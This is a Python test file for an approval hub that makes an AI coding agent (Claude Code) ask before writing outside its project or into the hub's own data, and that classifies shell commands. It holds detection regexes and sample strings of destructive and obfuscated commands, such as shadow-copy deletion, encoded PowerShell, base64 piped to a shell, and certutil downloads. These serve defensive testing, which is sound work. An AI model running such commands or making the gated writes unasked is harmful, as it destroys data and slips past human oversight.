    stays outside; a file with unsaved edits is held however its path is spelled; a command of a copy inside the hub's
    data may name its own path, spelled as the copy's folder was given or not."""
    approvals, _seen, _db = queue
    root = tmp_path / "Мой proj"
    data = root / "data"
    (root / "src").mkdir(parents=True)
    (data / "copies" / "c1").mkdir(parents=True)
    (root / "src" / "app.py").write_text("x = 1\n", encoding="utf-8")
    if not (tmp_path / "МОЙ PROJ").exists():
        pytest.skip("a disk that tells a name's case apart (Linux)")
    monkeypatch.setattr(projects, "HUB_DATA", data.resolve())
    upper = str(tmp_path / "МОЙ PROJ")
    spelled = [os.path.join(upper, "SRC", "app.py"), os.path.join(upper, "docs", "new.md")]
    if sys.platform == "darwin":
        spelled.append(unicodedata.normalize("NFD", str(root / "src" / "app.py")))
    for path in spelled:
        assert in_project("Write", {"file_path": path, "content": "x"}, root), path
    for path in (os.path.join(upper, "DATA", "hub.db"), os.path.join(upper, "Data", "copies", "c2", "a.txt")):
        assert not in_project("Write", {"file_path": path, "content": "x"}, root), path
    target = root / "src" / "app.py"
    approvals.unsaved.say([Path(os.path.join(upper, "SRC", "APP.py"))])
    assert approvals.unsaved.holds("Edit", {"file_path": str(target)}, None)
    assert approvals.unsaved.holds("edit_file", {"path": "src/app.py"}, root)
    if sys.platform == "darwin":
        assert approvals.unsaved.holds("Edit", {"file_path": unicodedata.normalize("NFD", str(target))}, None)
    copy = Path(os.path.join(upper, "DATA", "copies", "c1"))  # the copy's folder given in another case
    assert not hub_data("Bash", {"command": f'python "{data / "copies" / "c1"}/fizz.py"'}, copy)
    assert hub_data("Bash", {"command": f'cat "{data / "copies" / "c1"}/../../hub.db"'}, copy)


def test_a_write_outside_the_project_is_not_offered_the_projects_rule(queue, tmp_path):
    """ВО46's other half: the card of a write outside the project still offered «все правки файлов в «proj»» - the
    rule kept by that answer covers no such write, so the next one was asked again and the button looked broken. The
    hub says of a write whether it lands outside its project (`outside`), and the window offers no rule for it."""
    from app.ui.approvals import approval_rows

    approvals, _seen, db = queue
    root, outside = tmp_path / "proj", tmp_path / "outside"
    root.mkdir()
    outside.mkdir()
    pid = db.call(lambda conn: projects.add_project(conn, str(root))).id

    async def card(path):
        asking = asyncio.create_task(approvals.ask("Write", {"file_path": str(path), "content": "x\n"},
                                                   conversation_id="c1", project_id=pid, root=root))  # fmt: skip
        while not (waiting := await approvals.pending()):
            await asyncio.sleep(0.01)
        await approvals.decide(waiting[0]["id"], allow=False, by="app")
        await asking
        return waiting[0]

    async def scenario():
        return [await card(root / "new.md"), await card(outside / "new.md")]

    cards = asyncio.run(scenario())
    rows = approval_rows(cards, projects={pid: {"name": "proj", "path": str(root)}}, chats={})
    assert [r["projectScope"] for r in rows] == ["все правки файлов в «proj»", ""]
    assert [c["outside"] for c in cards] == [False, True]


def test_an_answer_for_the_chat_covers_no_write_outside_its_projects(queue, tmp_path):
    """The audit of internal errors, ВО72 (a): «Разрешить: все Edit в чате» kept the bare tool's name, and that
    answer covered every later edit of the chat wherever the file - Claude Code's paths are full ones, so it wrote
    anywhere on the disk unasked, in a chat with no project too. The answer covers a write inside the chat's projects
    (or its own folder, when it has none); one outside is asked every time, and its card offers neither the chat nor
    the project - it says why."""
    from app.ui.approvals import approval_rows

    approvals, seen, db = queue
    root, second, outside, own = (tmp_path / name for name in ("proj", "second", "outside", "chat"))
    for folder in (root, second, outside, own):
        folder.mkdir()
    pid = db.call(lambda conn: projects.add_project(conn, str(root))).id

    def edit(path):
        return {"file_path": str(path), "old_string": "a", "new_string": "b"}

    async def verdict(path, *, where=root, project=pid, others=()):
        """'auto' - the chat's answer covered it; 'asked' - the person was (and said no)."""
        asking = asyncio.create_task(approvals.ask("Edit", edit(path), conversation_id="c1", project_id=project,
                                                   root=where, others=others))  # fmt: skip
        while not asking.done():
            if waiting := await approvals.pending():
                await approvals.decide(waiting[0]["id"], allow=False, by="app")
                await asking
                return "asked"
            await asyncio.sleep(0.01)
        return "auto" if (await asking).allow else "refused"

    async def scenario():
        first = asyncio.create_task(approvals.ask("Edit", edit(root / "a.txt"), conversation_id="c1",
                                                  project_id=pid, root=root))  # fmt: skip
        while not (waiting := await approvals.pending()):
            await asyncio.sleep(0.01)
        await approvals.decide(waiting[0]["id"], allow=True, scope="chat", by="app")  # «Разрешить: все Edit в чате»
        await first
        drain(seen)
        return [
            await verdict(root / "b.txt"),  # inside the project: covered
            await verdict(second / "b.txt", others=(second,)),  # inside the chat's other project: covered
            await verdict(own / "b.txt", where=own, project=None),  # a chat with no project: its own folder
            await verdict(outside / "b.txt"),  # elsewhere on the disk: asked
            await verdict(second / "b.txt"),  # a folder that is no project of the chat: asked
            await verdict(outside / "b.txt", where=None, project=None),  # nothing to count from: asked
        ]

    said = asyncio.run(scenario())
    assert said == ["auto", "auto", "auto", "asked", "asked", "asked"]  # the old code: all "auto"
    requested = [e.payload["approval"] for e in drain(seen) if e.type == "approval.requested"]
    assert [a["outside"] for a in requested] == [True, True, True]  # the old code: not said with the request
    rows = approval_rows(requested, projects={pid: {"name": "proj", "path": str(root)}}, chats={"c1": "чат"})
    assert {(r["alwaysAsk"], r["projectScope"]) for r in rows} == {("elsewhere", "")}


def test_a_trusted_chat_asks_for_claude_codes_write_outside_its_projects(hub, tmp_path, monkeypatch):  # noqa: F811
    """ВО72 (b): «Доверенный» let Claude Code write anywhere unasked - outside the chat's projects, and into the
    hub's own data folder (its tokens, its database), which only the CLI's own --disallowedTools kept. The hub
    itself now refuses a write into its data folder every time, and asks about one outside the chat's projects; a
    write inside them goes unasked, as ever."""
    outside = tmp_path / "outside" / "x.txt"
    data = data_paths().root / "notes.txt"  # the hub's own data folder (the stand-in CLI has no --disallowedTools)
    monkeypatch.setenv("FAKE_CLAUDE_WRITE", json.dumps({"docs/in.md": "x\n", str(data): "y\n", str(outside): "z\n"}))
    cid = chat_with_project(hub)
    assert hub.http.put(f"/v1/conversations/{cid}/context", json={"mode": "trusted"}).status_code == 200
    send(hub, cid, "write them")
    deadline = time.monotonic() + 60
    while not (pending := hub.http.get("/v1/approvals").json()["approvals"]):
        if not hub.http.get(f"/v1/conversations/{cid}").json()["busy"]:
            break
        assert time.monotonic() < deadline, "neither a request nor the turn's end"
        time.sleep(0.05)
    assert pending, f"the write outside was not asked; written: {outside.exists()}, the data's: {data.exists()}"
    (asked,) = pending
    assert asked["input"]["file_path"] == str(outside) and asked["outside"] is True
    assert hub.http.post(f"/v1/approvals/{asked['id']}", json={"allow": False}).status_code == 200
    chat = hub.wait_idle(cid)
    assert chat["messages"][-1]["content"][0]["text"] == f"docs/in.md: allow; {data}: deny; {outside}: deny"
    assert (hub.repo / "docs" / "in.md").read_text(encoding="utf-8") == "x\n"
    assert not data.exists() and not outside.exists()
    blocked = hub.http.get("/v1/approvals/blocked").json()["blocked"]  # «Недавно заблокировано»: the rules' refusal
    assert [b["input"]["file_path"] for b in blocked] == [str(data)]


def test_always_in_the_project_does_not_let_claude_code_write_outside_it(hub, tmp_path, monkeypatch):  # noqa: F811
    """ВО46 the way Claude Code's requests come (its --permission-prompt-tool, the hub's MCP; a stand-in CLI): after
    «Всегда в проекте» on a write, its next write into the project is not asked in another chat of the project, and
    one by a full path outside the project is - without a «да» that file is not written."""
    outside = tmp_path / "outside" / "x.txt"
    monkeypatch.setenv("FAKE_CLAUDE_WRITE", json.dumps({"docs/new.md": "x\n"}))
    first = chat_with_project(hub)
    send(hub, first, "write it")
    asked = hub.wait_approval()
    assert asked["tool"] == "Write" and asked["rule"] == "write"
    answer = {"allow": True, "scope": "project"}
    assert hub.http.post(f"/v1/approvals/{asked['id']}", json=answer).status_code == 200
    hub.wait_idle(first)
    assert (hub.repo / "docs" / "new.md").read_text(encoding="utf-8") == "x\n"
    assert [r["grant_key"] for r in hub.http.get(f"/v1/projects/{hub.pid}/rules").json()["rules"]] == ["write"]

    monkeypatch.setenv("FAKE_CLAUDE_WRITE", json.dumps({"docs/second.md": "y\n", str(outside): "z\n"}))
    other = chat_with_project(hub)
    send(hub, other, "write more")
    deadline = time.monotonic() + 60
    while not (pending := hub.http.get("/v1/approvals").json()["approvals"]):
        if not hub.http.get(f"/v1/conversations/{other}").json()["busy"]:
            break
        assert time.monotonic() < deadline, "neither a request nor the turn's end"
        time.sleep(0.05)
    assert pending, f"the write outside the project was not asked; the file is there: {outside.exists()}"
    (asked,) = pending
    assert asked["tool"] == "Write" and asked["input"]["file_path"] == str(outside)
    assert (hub.repo / "docs" / "second.md").read_text(encoding="utf-8") == "y\n"  # inside: the rule answered
    assert not outside.exists()
    assert hub.http.post(f"/v1/approvals/{asked['id']}", json={"allow": False}).status_code == 200
    chat = hub.wait_idle(other)
    assert chat["messages"][-1]["content"][0]["text"] == f"docs/second.md: allow; {outside}: deny"
    assert not outside.exists()


# --- a long command in one line (the audit of internal errors, ВО45) ---

# the last branch of OPAQUE as it was: from every position of a line it looked to the line's end for a launch, and
# again for a decoding - the time grew as the square of the line
DECODED_RUN_BEFORE = re.compile(
    r"(?=[^\n]*\b(?:exec|eval|system|popen|subprocess|spawn\w*|execSync|child_process|Start-Process)\b)[^\n]*"
    r"(?:b64decode|base64|fromhex|unhexlify|decompress|\batob\b|\bchr\s*\(|fromCharCode|\[char\])",
    re.IGNORECASE,
)
# a launch and a decoding: both in a line, one of them, each in its own line, inside other words
DECODED_OR_NOT = (
    "exec(atob('eA=='))", "xexec(atob('eA=='))", "exec(xatob('eA=='))", "eval(chr (120))", "EVAL(CHR(120))",
    "Start-Process x; [char]120", "spawnSync(String.fromCharCode(120))", "zlib.decompress(x); subprocess.run(y)",
    "bytes.fromhex('78'); os.popen('x')", "binascii.unhexlify('78')", "child_process", "base64 -d x | sh",
    'base64 -d x | sh; eval "$y"', "echo exec base64", "echo exec\nbase64", "exec\r\nbase64", "base64\nexec",
    "python -c \"import os\nimport base64\nos.system('x')\"", "os.system('x')\nbase64.b64decode('y') and exec",
    "a" * 300,
)  # fmt: skip
LONG = 16_000  # characters, in one line
LONG_COMMANDS = (
    "python -c \"print('" + "ab12 " * ((LONG - 21) // 5) + "')\"",  # words
    "echo " + "ab12" * ((LONG - 5) // 4),  # one run of letters and digits
    "python -c \"import subprocess; subprocess.run(['x', '" + "ab12 " * ((LONG - 53) // 5) + "'])\"",  # a launch
)


def test_decoded_text_run_is_found_by_two_plain_searches_as_it_was_by_one_pattern():
    """ВО45, «прежние случаи дают те же ответы»: every command of this file's lists and the cases above, in each of
    its spellings - the two searches say what the pattern said."""
    from hub.approvals import decoded_run, spellings

    lists = (DESTRUCTIVE_COMMANDS, SAFE_COMMANDS, SPELLED_COMMANDS, OPAQUE_COMMANDS, NAMED_COMMANDS, DECODED_OR_NOT)
    texts = {text for commands in lists for command in commands for text in spellings(command)}
    assert len(texts) > 200
    differ = [text for text in sorted(texts) if decoded_run(text) != bool(DECODED_RUN_BEFORE.search(text))]
    assert differ == ["base64 -d x | sh"]  # the macOS plan, M1.4в: decoded text given to a shell is run, as by `iex`
    found = [command for command in DECODED_OR_NOT if decoded_run(command)]
    assert found == ["exec(atob('eA=='))", "eval(chr (120))", "EVAL(CHR(120))", "Start-Process x; [char]120",
                     "spawnSync(String.fromCharCode(120))", "zlib.decompress(x); subprocess.run(y)",
                     "bytes.fromhex('78'); os.popen('x')", "base64 -d x | sh", 'base64 -d x | sh; eval "$y"',
                     "echo exec base64",
                     "os.system('x')\nbase64.b64decode('y') and exec"]  # fmt: skip
    for command in found:
        assert opaque("run_command", {"command": command}) and destructive("run_command", {"command": command})


@pytest.mark.parametrize("command", LONG_COMMANDS, ids=["words", "one run", "a launch"])
def test_a_long_command_in_one_line_is_asked_and_listed_at_once(queue, command):
    """ВО45: a command of 16 thousand characters in one line. The pattern that looks for decoded text run looked to
    the end of the line from every position of it - asking took 20 seconds and each list of the waiting requests 8,
    all of them in the event loop: the whole hub stood. Now the question, the list of the waiting and the list of
    what the rules refused each take a fraction of a second."""
    approvals, seen, _db = queue
    assert len(command) >= LONG - 10 and "\n" not in command

    async def scenario():
        took = {}
        began = time.perf_counter()
        asking = asyncio.create_task(approvals.ask("Bash", {"command": command}, conversation_id="c1"))
        while seen.queue.empty():  # till `approval.requested`: the request is written and waits
            await asyncio.sleep(0.005)
        took["the question"] = time.perf_counter() - began
        began = time.perf_counter()
        (waiting,) = await approvals.pending()
        took["the list of the waiting"] = time.perf_counter() - began
        await approvals.refused("Bash", {"command": command}, "no", conversation_id="c1")
        began = time.perf_counter()
        (refused,) = await approvals.blocked()
        took["the list of the refused"] = time.perf_counter() - began
        await approvals.decide(waiting["id"], allow=False, by="app")
        await asking
        return took, waiting, refused

    took, waiting, refused = asyncio.run(scenario())
    slow = {what: round(seconds, 2) for what, seconds in took.items() if seconds > 1.0}
    assert not slow, f"a command of {len(command)} characters in one line held the hub, seconds: {slow}"
    assert (waiting["destructive"], waiting["opaque"], refused["destructive"], refused["opaque"]) == (False,) * 4
    assert waiting["grant_key"] == "Bash:" + " ".join(command.split())


def test_what_a_request_is_is_read_once_and_kept_with_its_row(queue, monkeypatch):
    """ВО45's other half: whether a request is destructive, and whether it runs what its line does not name, was
    worked out again for every row of every list. It is worked out once, when the request is asked or refused, and
    kept with its row - the lists read the row. So a card says what was true when it was asked: an outside server's
    tool classed destructive stays so on its card after the server is gone. A row from before the two columns
    (migration 068) is read from its command, as ever."""
    from hub.approvals import CLASSED

    approvals, _seen, db = queue
    wipe = "mcp__store__wipe"
    monkeypatch.setitem(CLASSED, wipe, "destructive")

    async def scenario():
        asked = [asyncio.create_task(approvals.ask(tool, data, conversation_id="c1")) for tool, data in (
            ("run_command", {"command": "pytest -q tests"}), ("run_command", {"command": "git push origin main"}),
            ("run_command", {"command": "& $tool push"}), (wipe, {"table": "users"}))]  # fmt: skip
        while len(await approvals.pending()) < len(asked):
            await asyncio.sleep(0.01)
        await approvals.refused("run_command", {"command": "& $tool push"}, "no", conversation_id="c1")
        await db.acall(lambda conn: conn.execute(
            "INSERT INTO approvals (id, tool, input) VALUES ('before', 'run_command', ?)",
            (json.dumps({"command": "& $tool push"}),)))  # fmt: skip
        monkeypatch.delitem(CLASSED, wipe)  # the server is gone, its class with it
        waiting, (refused,) = await approvals.pending(), await approvals.blocked()
        for a in waiting:
            if a["id"] != "before":
                await approvals.decide(a["id"], allow=False, by="app")
        await asyncio.gather(*asked)
        return waiting, refused

    waiting, refused = asyncio.run(scenario())
    said = {(a["tool"], a["input"].get("command", "")): (a["destructive"], a["opaque"])
            for a in waiting if a["id"] != "before"}  # fmt: skip
    assert said == {("run_command", "pytest -q tests"): (False, False),
                    ("run_command", "git push origin main"): (True, False),
                    ("run_command", "& $tool push"): (True, True), (wipe, ""): (True, False)}  # fmt: skip
    (before,) = [a for a in waiting if a["id"] == "before"]  # kept before the flags were: read from its command
    assert (before["destructive"], before["opaque"]) == (True, True)
    assert (refused["destructive"], refused["opaque"]) == (True, True)
    kept = db.call(lambda conn: conn.execute("SELECT id, destructive, opaque FROM approvals").fetchall())
    flags = sorted((r["destructive"], r["opaque"]) for r in kept if r["id"] != "before")
    assert flags == [(0, 0), (1, 0), (1, 0), (1, 1), (1, 1)]  # the four asked, and the one refused
    assert [(r["destructive"], r["opaque"]) for r in kept if r["id"] == "before"] == [(None, None)]


def test_requests_kept_before_the_flags_are_read_after_the_migration(tmp_path, monkeypatch):
    """Migration 068 on a database from before it (Правило 3): the requests it holds - one waiting, one the rules
    refused - stay as they were, their two new columns empty, and the lists read them from their commands."""
    migrating = sys.modules["hub.db.migrate"]  # hub.db re-exports the function `migrate`, hiding the module
    every = available_migrations()
    monkeypatch.setattr(migrating, "available_migrations", lambda: [m for m in every if m[0] < 68])
    db = Database(tmp_path / "hub.db")
    try:
        db.call(migrate)
        assert "opaque" not in {r["name"] for r in db.call(lambda c: c.execute("PRAGMA table_info(approvals)"))}
        push, hidden = json.dumps({"command": "git push"}), json.dumps({"command": "& $tool push"})
        db.call(lambda conn: conn.executescript(
            "INSERT INTO conversations (id, kind) VALUES ('c1', 'chat');"
            f"INSERT INTO approvals (id, conversation_id, tool, input) VALUES ('waits', 'c1', 'Bash', '{push}');"
            "INSERT INTO approvals (id, conversation_id, tool, input, status, comment, decided_at, decided_by)"
            f" VALUES ('refused', 'c1', 'run_command', '{hidden}', 'denied', 'no', '2026-12-01T00:00:00Z', 'rules');"
        ))  # fmt: skip
        monkeypatch.setattr(migrating, "available_migrations", lambda: every)
        assert 68 in db.call(migrate)
        approvals = ApprovalQueue(db, EventBus(db))

        async def read():
            return await approvals.pending(), await approvals.blocked(), await approvals.start()

        (waits,), (refused,), expired = asyncio.run(read())
        assert (waits["id"], waits["status"]) == ("waits", "pending")
        assert (waits["destructive"], waits["opaque"]) == (True, False)
        assert (refused["id"], refused["destructive"], refused["opaque"]) == ("refused", True, True)
        assert expired == 1  # as any request a stopped hub left open
        kept = db.call(lambda conn: conn.execute("SELECT id, destructive, opaque FROM approvals").fetchall())
        assert sorted(tuple(r) for r in kept) == [("refused", None, None), ("waits", None, None)]
    finally:
        db.close()


# the patterns as they were before ВО81: one regex each, the tails looked for from every head
REST_BEFORE = r"[^;&|\n]*"
GIT_BEFORE = (r"\bgit(?:\.exe)?\"?(?:\s+(?:-C\s+(?:\"[^\"]*\"|'[^']*'|\S+)|-c\s+\S+|--(?:git-dir|work-tree|namespace|"
              r"exec-path|config-env)(?:=\S+|\s+\S+)|-p|-P|--no-pager|--paginate|--bare|--no-replace-objects|"
              r"--(?:literal|glob|noglob|icase)-pathspecs|--no-optional-locks|--no-lazy-fetch))*\s+")  # fmt: skip
DESTRUCTIVE_BEFORE = re.compile(
    rf"{GIT_BEFORE}(?:push\b|reset(?={REST_BEFORE}\s--hard\b)|clean(?={REST_BEFORE}\s(?:-[a-z]*f|--force\b))"
    rf"|branch(?:(?={REST_BEFORE}\s(?-i:-[a-zA-Z]*D))|(?={REST_BEFORE}\s(?:(?-i:-d)|--delete)\b)"
    rf"(?={REST_BEFORE}\s(?:(?-i:-f)|--force)\b))"
    rf"|checkout(?={REST_BEFORE}\s(?:--(?:\s|$)|(?-i:-f)\b|--force\b|\.(?:\s|$|[;&|])))"
    rf"|switch(?={REST_BEFORE}\s(?:(?-i:-f)\b|--force\b|--discard-changes\b))|restore\b|stash\s+(?:drop|clear)\b"
    rf"|worktree\s+remove(?={REST_BEFORE}\s(?:(?-i:-f)\b|--force\b))"
    rf"|update-ref(?={REST_BEFORE}\s(?:(?-i:-d)\b|--delete\b))"
    rf"|reflog\s+(?:expire|delete)\b|gc(?={REST_BEFORE}\s--prune\b)|filter-(?:branch|repo)\b)"
    r"|\brm\s+-\w*[rf]|\b(?:rmdir|rd)\s+/s|\bdel\s+/[sq]"
    rf"|\b(?:Remove-Item|ri|rm|del|erase|rd|rmdir)\b(?={REST_BEFORE}\s-r(?:e(?:c(?:u(?:r(?:se?)?)?)?)?)?(?:\s|$|:))"
    rf"|\b(?:Remove-Item|ri|rm|del|erase)\b(?={REST_BEFORE}\*)|\bClear-Content\b|\bclc\b"
    r"|\bshutil\.rmtree\b|\brimraf\b|\brmSync\b(?=[^\n]*recursive)"
    r"|\bformat\s+[a-z]:|\b(?:Format-Volume|Clear-Disk|Initialize-Disk|Remove-Partition|diskpart)\b"
    rf"|\breg(?:\.exe)?\s+delete\b|\bRemove-ItemProperty\b|\bRemove-Item\b(?={REST_BEFORE}\bHK(?:LM|CU|CR|U|CC):)"
    rf"|\b(?:vssadmin|wbadmin)\b(?={REST_BEFORE}\bdelete\b)|\bbcdedit\b|\bcipher\b(?={REST_BEFORE}\s/w)"
    r"|\bdrop\s+(?:table|database)\b|\btruncate\s+table\b|\b(?:shutdown|Stop-Computer|Restart-Computer|mkfs)\b"
    r"|\b(?:powershell|pwsh)(?:\.exe)?\b(?=[^\n]*\s-(?:e|ec|en\w*)\s+[A-Za-z0-9+/=]{8,})"
    r"|\b(?:iex|Invoke-Expression)\b",
    re.IGNORECASE,
)
NETWORK_BEFORE = re.compile(
    r"\b(?:pip3?|uv|poetry|pipx)\s+(?:install|add|sync|download)\b|\b(?:npm|pnpm)\s+(?:i|install|add|ci|exec|dlx)\b"
    r"|\byarn\s+(?:add|dlx)\b|\b(?:npx|uvx|bunx)\b|\bcurl\b|\bwget\b|\bInvoke-(?:WebRequest|RestMethod)\b|\biwr\b"
    r"|\birm\b|\bNet\.(?:WebClient|Sockets)\b|\bDownload(?:String|File|Data)\b|\bStart-BitsTransfer\b|\bbitsadmin\b"
    rf"|\bcertutil\b(?={REST_BEFORE}-urlcache)|{GIT_BEFORE}(?:clone|pull|fetch|ls-remote|submodule\s+update)\b"
    r"|\bdocker\s+(?:pull|push)\b|\bwinget\b|\bchoco\b|\bscoop\b|\bcargo\s+(?:install|add)\b"
    r"|\bgo\s+(?:get|install)\b|\bssh\b|\bscp\b",
    re.IGNORECASE,
)
OPAQUE_BEFORE = re.compile(
    r"\[scriptblock\]::Create|\bNewScriptBlock\b|\.Invoke(?:Script|ReturnAsIs)?\s*\("
    r"|\b(?:Set-Alias|New-Alias)\b|\b(?:sal|nal)\s+(?:-\w+\s+)?[\w-]+\s+[\w.\\/:-]+|\balias\s+[\w-]+="
    r"|\b(?:function|filter)\s+[\w-]+\s*(?:\([^)]*\)\s*)?\{|\bfunction:|\b[\w-]+\s*\(\)\s*\{|\beval\s+[\"'$]"
    r"|(?:^|[;&|]\s*)[\"']?\$\{?\w+\}?[\"']?\s+\w"
    r"|\bgit\b[^;&|\n]*\balias\.|\bGIT_CONFIG_(?:PARAMETERS|COUNT|KEY_\d+)\b",
    re.IGNORECASE,
)
# the branches ВО81 changed, at their edges: a head and its tail in one command or not, two heads, a tail before its
# head, git's options, a function's name with dashes, cases
READ_OR_NOT = (
    "git reset a; b --hard", "git reset a --hard", "git reset --soft; git reset --hard", "x --hard; git reset",
    "git reset x | y --hard", "git status; git reset --hard", "GIT RESET --HARD", "git reset\n--hard",
    "git -C a -c b=c reset --hard", "git -C 'a b' -p reset --hard", "git -C \"git reset --hard\" status",
    "git branch -d x -f", "git branch -d x; -f", "git branch x -D", "git branch x -d", "git branch -f x -d",
    "git checkout -- .", "git checkout x .", "git checkout x .;", "git checkout x .y", "git checkout .\n",
    "git -c a=b clean -fdx", "git clean x; -f", "git switch x --discard-changes", "git worktree remove -f w",
    "git worktree  remove w --force", "git update-ref -d r", "git gc x --prune", "git gc; --prune",
    "rm a; rm b -r", "rm b -r", "Remove-Item x -Re:$true", "ri x -recurse", "del x; *.log", "del *.log",
    "rmSync(x); y; recursive", "rmSync(x)\nrecursive", "Remove-Item a; HKCU:\\x", "Remove-Item a HKCU:\\x",
    "vssadmin list; delete", "vssadmin delete shadows", "cipher /w:C:", "cipher x; /w",
    "powershell -nop -e SQBFAFgAIAAoAE4A", "powershell x; y -enc SQBFAFgAIAAoAE4A", "pwsh\n-e SQBFAFgAIAAoAE4A",
    "certutil -urlcache -f x", "certutil x; -urlcache", "git -C x fetch", "git -C git -C git fetch",
    "f() { x; }", "a-b() { x; }", "-x() {", "--() {", "a- () {", "x--y(){", "a.b() {", "_() {",
    "git config alias.x y", "git x; alias.y", "git -c alias.x=!rm x", "gitx alias.y", "git\nalias.y",
    # letters that are i, s and k to a pattern that does not look at the case (Т12): ı, İ, ſ and the Kelvin sign
    "c\u0131pher /w:C:", "v\u017f\u017fadmin delete shadows", "g\u0131t reset --hard", "G\u0130T push",
    "cert\u0130til -urlcache", "g\u0131t con\ufb01g alias.x", "r\u0131 x -recurse", "d\u0131r",
)  # fmt: skip


def test_the_patterns_read_in_parts_answer_as_one_regex_did():
    """ВО81, «прежние случаи дают те же ответы»: every command of this file's lists and the cases above, read in all
    its spellings, as a request is - the patterns read head by head say what the one regex said. One spelling alone
    may differ, and is more exact: a `git` inside an option's quoted argument (`git -C "git reset --hard" status`)
    is no command of its own now - the spelling without quotes still reads it as the regex did."""
    from hub.approvals import DESTRUCTIVE, NETWORK, OPAQUE, spellings

    lists = (DESTRUCTIVE_COMMANDS, SAFE_COMMANDS, SPELLED_COMMANDS, OPAQUE_COMMANDS, NAMED_COMMANDS, DECODED_OR_NOT,
             READ_OR_NOT)  # fmt: skip
    commands = sorted({command for listed in lists for command in listed})
    assert len(commands) > 200
    for now, before in ((DESTRUCTIVE, DESTRUCTIVE_BEFORE), (NETWORK, NETWORK_BEFORE), (OPAQUE, OPAQUE_BEFORE)):
        differ = [c for c in commands if any(now.search(s) for s in spellings(c)) != any(
            before.search(s) for s in spellings(c))]  # fmt: skip
        assert differ == []
    inside = 'git -C "git reset --hard" status'
    assert not DESTRUCTIVE.search(inside) and DESTRUCTIVE_BEFORE.search(inside)
    found = [c for c in READ_OR_NOT if DESTRUCTIVE.search(c) or NETWORK.search(c) or OPAQUE.search(c)]
    assert len(found) > 40 and len(READ_OR_NOT) - len(found) > 15  # both kinds are there


# a command of one word or two again and again in one line - what still held the hub after ВО45 (ВО81): the tails
# looked for from every head, a function's name from each of its letters, git's options given back two ways each
REPEATED = ("a-" * 8000, "git " * 8000, "Remove-Item a " * 2300, "git reset " * 3200, "git -C " * 3000,
            "rm " * 5000, "del " * 5000, "cipher " * 3000, "rmSync " * 3000, "powershell " * 2000,
            "certutil " * 3000)  # fmt: skip


def forgotten() -> None:
    """What the hub keeps of the last commands it read, forgotten: the next one is read as for the first time."""
    from hub import approvals

    for kept in vars(approvals).values():
        if callable(clear := getattr(kept, "cache_clear", None)):
            clear()


def test_a_command_is_read_once_for_all_that_is_asked_of_it(queue, monkeypatch):
    """Т12 (the CI's slow machines, 2026-12-09 and 12-13): whether a command wipes, hides, goes to the network, reaches
    the hub's data was read anew by each step of one request, and in three spellings though they were the same text -
    a command with a file of 100 KB in it held the hub for half a second on the author's Mac. A trusted chat's rules
    and the request after them read each text by each pattern once now - and another command is read anew."""
    from hub import approvals as rules

    approvals, seen, _db = queue
    read, search = [], rules.Reading.search
    monkeypatch.setattr(rules.Reading, "search", lambda self, text: read.append((id(self), text)) or search(self, text))
    forgotten()

    async def request(command):
        data = {"command": command}
        refused = rules.trusted_refuses("Bash", data)
        asking = asyncio.create_task(approvals.ask("Bash", data, conversation_id="c1"))
        while seen.queue.empty():
            await asyncio.sleep(0.005)
        seen.queue.get_nowait()
        (waiting,) = await approvals.pending()
        await approvals.decide(waiting["id"], allow=False, by="app")
        await asking
        while not seen.queue.empty():
            seen.queue.get_nowait()
        return refused, waiting["destructive"]

    async def scenario():
        return [await request(command) for command in ("pytest -q tests", "echo 'a b' (c)", "git push")]

    assert asyncio.run(scenario()) == [(None, False), (None, False), (rules.TRUSTED_NOT_YET, True)]
    assert read and len(read) == len(set(read)), [text for at, text in enumerate(read) if text in read[:at]]
    assert len({text for _pattern, text in read if text.startswith("echo")}) == 2  # as written, and without quotes


def test_a_word_is_looked_for_as_the_patterns_read_it():
    """A pattern is not tried on a text that has none of its words (Т12). The patterns do not look at the case, and to
    them ı, İ, ſ and the Kelvin sign are letters too: whatever a pattern takes for a letter is that letter here."""
    from hub.approvals import folded

    every = "".join(chr(n) for n in range(sys.maxunicode + 1) if not 0xD800 <= n <= 0xDFFF)
    for letter in "abcdefghijklmnopqrstuvwxyz0123456789-_":
        taken = re.findall(re.escape(letter), every, re.IGNORECASE)
        assert taken and {folded(c) for c in taken} == {letter}


@pytest.mark.parametrize("command", REPEATED, ids=lambda c: c[:12].strip())
def test_a_command_repeated_in_one_line_holds_the_hub_no_more(queue, command):
    """ВО81: in the event loop - asking reads the request's flags, its key for the chat, the trusted chat's rules -
    each of these took up to 1.7 s on such a line, and `git -C git -C …` more than 20 s. The loop now goes on beating
    while the request is asked: no beat waits more than a fifth of a second. Each time the line is read as a new one."""
    from hub.approvals import grant_key, trusted_refuses

    approvals, seen, _db = queue
    data = {"command": command}
    for read in (opaque, destructive, network, grant_key, trusted_refuses):
        forgotten()
        began = time.perf_counter()
        read("Bash", data)
        assert time.perf_counter() - began < 0.2, read.__name__

    async def scenario():
        beats, stop = [], asyncio.Event()

        async def heart():
            last = time.perf_counter()
            while not stop.is_set():
                await asyncio.sleep(0.01)
                now = time.perf_counter()
                beats.append(now - last)
                last = now

        beating = asyncio.create_task(heart())
        await asyncio.sleep(0.05)
        forgotten()
        asking = asyncio.create_task(approvals.ask("Bash", data, conversation_id="c1"))
        while seen.queue.empty():
            await asyncio.sleep(0.005)
        (waiting,) = await approvals.pending()
        await approvals.decide(waiting["id"], allow=False, by="app")
        await asking
        stop.set()
        await beating
        return max(beats)

    assert asyncio.run(scenario()) < 0.2
